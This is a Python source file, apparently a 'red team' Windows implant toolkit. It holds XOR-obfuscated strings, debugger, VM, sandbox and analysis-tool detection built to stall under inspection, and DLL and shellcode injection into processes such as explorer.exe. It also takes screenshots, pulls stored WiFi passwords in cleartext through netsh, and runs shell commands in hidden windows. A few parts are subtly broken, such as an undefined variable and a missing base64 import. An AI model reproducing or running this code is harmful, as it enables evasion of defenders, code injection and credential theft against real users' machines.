import os
import sys
import ctypes
import random
import string
import subprocess
import time
import psutil
import hashlib
import hmac
import threading
from functools import wraps
from PIL import ImageGrab

class StringObfuscator:
    
    @staticmethod
    def obfuscate(plaintext, key="RedTeamKey2024"):
        """XOR encrypt a string with a key."""
        result = []
        for i, char in enumerate(plaintext):
            result.append(chr(ord(char) ^ ord(key[i % len(key)])))
        return ''.join(result)
    
    @staticmethod
    def deobfuscate(ciphertext, key="RedTeamKey2024"):
        """XOR decrypt - same as encrypt."""
        return StringObfuscator.obfuscate(ciphertext, key)
    
    @staticmethod
    def generate_key(length=16):
        """Generate a random key for string encryption."""
        return ''.join(random.choices(string.ascii_letters + string.digits, k=length))


OBFUSCATED = {
    "vmware": StringObfuscator.obfuscate("vmtoolsd.exe"),
    "vmware_tray": StringObfuscator.obfuscate("vmwaretray.exe"),
    "vbox": StringObfuscator.obfuscate("VBoxService.exe"),
    "sandboxie": StringObfuscator.obfuscate("SbieDll.dll"),
    "reg_key": StringObfuscator.obfuscate("Software\\Microsoft\\Windows\\CurrentVersion\\Run"),
    "task_name": StringObfuscator.obfuscate("WindowsUpdater"),
}

class AntiAnalysis:
    
    @staticmethod
    def is_debugger_present():
        """Check if debugger is attached."""
        try:
            return ctypes.windll.kernel32.IsDebuggerPresent() != 0
        except:
            return False
    
    @staticmethod
    def check_remote_debugger():
        """Check for remote debugger (NtQueryInformationProcess)."""
        try:
            process_handle = ctypes.windll.kernel32.GetCurrentProcess()
            buffer = ctypes.c_ulong()
            ctypes.windll.ntdll.NtQueryInformationProcess(
                process_handle, 0x1F, ctypes.byref(buffer), 4, None
            )
            return buffer.value != 0
        except:
            return False
    
    @staticmethod
    def is_vm():
        """Enhanced VM detection with multiple vectors."""
        vm_processes = [
            StringObfuscator.deobfuscate(OBFUSCATED["vmware"]),
            StringObfuscator.deobfuscate(OBFUSCATED["vmware_tray"]),
            StringObfuscator.deobfuscate(OBFUSCATED["vbox"]),
            "VBoxTray.exe",
            "vmwareuser.exe",
            "qemu-ga.exe",
        ]
        
        try:
            for proc in psutil.process_iter(['name']):
                if proc.info['name'] and proc.info['name'].lower() in [p.lower() for p in vm_processes]:
                    return True
        except:
            pass
        
        try:
            import uuid
            mac = uuid.getnode()
            mac_prefix = (mac >> 32) & 0xFFFFFF
            if mac_prefix in [0x000C29, 0x080027, 0x001C42]:
                return True
        except:
            pass
        
        vm_paths = [
            os.path.expanduser('~\\AppData\\Local\\VMware'),
            "C:\\Program Files\\VMware",
            "C:\\Program Files\\Oracle\\VirtualBox Guest Additions",
        ]
        for path in vm_paths:
            if os.path.exists(path):
                return True
        
        return False
    
    @staticmethod
    def is_sandboxie():
        """Check for Sandboxie."""
        try:
            return StringObfuscator.deobfuscate(OBFUSCATED["sandboxie"]) in str(ctypes.windll.kernel32.GetModuleHandleW(b"SbieDll.dll"))
        except:
            return False
    
    @staticmethod
    def is_analysis_tool():
        """Check for common analysis tools."""
        analysis_tools = [
            "processhacker.exe",
            "procexp.exe", 
            "wireshark.exe",
            "fiddler.exe",
            "charles.exe",
            "x64dbg.exe",
            "ollydbg.exe",
            "ida.exe",
            "x32dbg.exe",
        ]
        
        try:
            for proc in psutil.process_iter(['name']):
                if proc.info['name'] and proc.info['name'].lower() in analysis_tools:
                    return True
        except:
            pass
        return False
    
    @staticmethod
    def timing_check():
        """Timing-based detection - sandbox often runs code slowly."""
        start = time.time()
        iterations = 1000000
        for _ in range(iterations):
            _ = hashlib.sha256(b"test").hexdigest()
        elapsed = time.time() - start
        
        if elapsed > 5.0:
            return True
        return False
    
    @staticmethod
    def run_checks():
        """Run all anti-analysis checks."""
        checks = [
            AntiAnalysis.is_debugger_present,
            AntiAnalysis.check_remote_debugger,
            AntiAnalysis.is_vm,
            AntiAnalysis.is_sandboxie,
            AntiAnalysis.is_analysis_tool,
            AntiAnalysis.timing_check,
        ]
        
        for check in checks:
            try:
                if check():
                    while True:
                        time.sleep(random.randint(60, 3600))
            except:
                pass
        
        return True
    
    @staticmethod
    def sleep_jitter(seconds):
        """Sleep with random jitter to avoid timing analysis."""
        jitter = random.uniform(0.5, 1.5)
        time.sleep(seconds * jitter)


# ============================================================================

class ProcessInjector:
    
    @staticmethod
    def get_target_process(target_name="explorer.exe"):
        """Find a target process to inject into."""
        try:
            for proc in psutil.process_iter(['pid', 'name']):
                if proc.info['name'] and proc.info['name'].lower() == target_name.lower():
                    return proc.info['pid']
        except:
            pass
        return None
    
    @staticmethod
    def open_process(pid):
        """Open a process with necessary privileges."""
        try:
            return ctypes.windll.kernel32.OpenProcess(
                0x1F0FFF,  # All access
                False,
                pid
            )
        except:
            return None
    
    @staticmethod
    def virtual_alloc_ex(process_handle, size):
        """Allocate memory in remote process."""
        try:
            return ctypes.windll.kernel32.VirtualAllocEx(
                process_handle,
                None,
                size,
                0x3000,  # MEM_COMMIT | MEM_RESERVE
                0x40     # PAGE_EXECUTE_READWRITE
            )
        except:
            return None
    
    @staticmethod
    def write_memory(process_handle, address, data):
        """Write data to remote process memory."""
        try:
            buffer = ctypes.create_string_buffer(data)
            return ctypes.windll.kernel32.WriteProcessMemory(
                process_handle,
                address,
                buffer,
                len(data),
                None
            ) != 0
        except:
            return False
    
    @staticmethod
    def create_remote_thread(process_handle, address):
        """Create a remote thread at the specified address."""
        try:
            thread_id = ctypes.c_ulong()
            return ctypes.windll.kernel32.CreateRemoteThread(
                process_handle,
                None,
                0,
                address,
                None,
                0,
                ctypes.byref(thread_id)
            ) != 0
        except:
            return False
    
    @staticmethod
    def inject_dll(pid, dll_path):
        """Inject a DLL into a remote process using LoadLibrary technique."""
        process_handle = ProcessInjector.open_process(pid)
        if not process_handle:
            return False
        
        try:
            # Allocate memory for DLL path
            dll_path_bytes = dll_path.encode() + b'\x00'
            remote_address = ProcessInjector.virtual_alloc_ex(process_handle, len(dll_path_bytes))
            if not remote_address:
                return False
            
            # Write DLL path
            if not ProcessInjector.write_memory(process_handle, remote_address, dll_path_bytes):
                return False
            
            # Get LoadLibraryA address
            kernel32 = ctypes.WinDLL("kernel32.dll", use_last_error=True)
            load_library = kernel32.LoadLibraryA
            
            # Create remote thread
            if not ProcessInjector.create_remote_thread(process_handle, load_library_addr):
                return False
            
            return True
        finally:
            ctypes.windll.kernel32.CloseHandle(process_handle)
    
    @staticmethod
    def inject_shellcode(pid, shellcode):
        """Inject and execute shellcode in a remote process."""
        process_handle = ProcessInjector.open_process(pid)
        if not process_handle:
            return False
        
        try:
            # Allocate memory
            remote_address = ProcessInjector.virtual_alloc_ex(process_handle, len(shellcode))
            if not remote_address:
                return False
            
            # Write shellcode
            if not ProcessInjector.write_memory(process_handle, remote_address, shellcode):
                return False
            
            # Execute
            return ProcessInjector.create_remote_thread(process_handle, remote_address)
        finally:
            ctypes.windll.kernel32.CloseHandle(process_handle)


# ============================================================================
# MEMORY ENCRYPTION - Encrypt payload in memory
# ============================================================================

class MemoryEncryptor:
    """Encrypt/decrypt data in memory to avoid detection."""
    
    @staticmethod
    def xor_encrypt(data, key):
        """XOR encrypt data with a key."""
        return bytes([
            data[i] ^ key[i % len(key)]
            for i in range(len(data))
        ])
    
    @staticmethod
    def decrypt_to_memory(encrypted_data, key):
        """Decrypt data and return as bytes buffer."""
        decrypted = MemoryEncryptor.xor_encrypt(encrypted_data, key)
        return decrypted


# ============================================================================
# MISC UTILITIES
# ============================================================================

class MiscUtils:
    """Utility functions for red team operations."""
    
    @staticmethod
    def random_string(length=10):
        """Generate a random string."""
        return ''.join(random.choices(string.ascii_letters + string.digits, k=length))
    
    @staticmethod
    def random_filename(extension=".tmp"):
        """Generate a random filename with extension."""
        return f"{MiscUtils.random_string(12)}{extension}"
    
    @staticmethod
    def take_screenshot():
        """Capture screenshot and return as base64."""
        try:
            screenshot = ImageGrab.grab()
            screenshot_path = os.path.join(os.getenv('TEMP'), MiscUtils.random_filename(".png"))
            screenshot.save(screenshot_path, "PNG")
            with open(screenshot_path, "rb") as f:
                return base64.b64encode(f.read()).decode('utf-8')
        except Exception as e:
            return None
    
    @staticmethod
    def get_wifi_passwords():
        """Retrieve stored WiFi passwords."""
        try:
            output = subprocess.check_output(
                'netsh wlan show profile', 
                shell=True, 
                stderr=subprocess.DEVNULL
            ).decode()
            profiles = [line.split(':')[1].strip() for line in output.split('\n') if "All User Profile" in line]
            wifi_data = []
            for profile in profiles:
                try:
                    profile_info = subprocess.check_output(
                        f'netsh wlan show profile name="{profile}" key=clear',
                        shell=True,
                        stderr=subprocess.DEVNULL
                    ).decode()
                    for line in profile_info.split('\n'):
                        if "Key Content" in line:
                            password = line.split(':')[1].strip()
                            wifi_data.append({"ssid": profile, "password": password})
                            break
                    else:
                        wifi_data.append({"ssid": profile, "password": "[OPEN]"})
                except:
                    wifi_data.append({"ssid": profile, "password": "[FAILED]"})
            return wifi_data
        except:
            return []
    
    @staticmethod
    def get_system_info():
        """Gather basic system information."""
        return {
            "username": os.getenv('USERNAME', 'Unknown'),
            "computer_name": os.getenv('COMPUTERNAME', 'Unknown'),
            "os_version": os.sys.platform,
            "architecture": "x64" if ctypes.sizeof(ctypes.c_void_p) == 8 else "x86",
            "process_count": len(psutil.pids()),
        }
    
    @staticmethod
    def execute_command(cmd, hidden=True):
        """Execute a shell command and return output."""
        try:
            startupinfo = subprocess.STARTUPINFO()
            startupinfo.dwFlags |= subprocess.STARTF_USESHOWWINDOW
            if hidden:
                startupinfo.wShowWindow = 0  # SW_HIDE
            
            result = subprocess.run(
                cmd,
                shell=True,
                capture_output=True,
                text=True,
                startupinfo=startupinfo,
                timeout=30
            )
            return {
                "success": True,
                "stdout": result.stdout,
                "stderr": result.stderr,
                "return_code": result.returncode
            }
        except Exception as e:
            return {
                "success": False,
                "error": str(e)
            }
    
    @staticmethod
    def base64_encode(data):
        """Base64 encode bytes or string."""
        if isinstance(data, str):
            data = data.encode('utf-8')
        return base64.b64encode(data).decode('utf-8')
    
    @staticmethod
    def base64_decode(data):
        """Base64 decode to bytes."""
        return base64.b64decode(data)
    
    @staticmethod
    def delay_execution(func, delay=0):
        """Execute a function after a random delay."""
        def wrapper():
            if delay > 0:
                AntiAnalysis.sleep_jitter(delay)
            return func()
        return wrapper
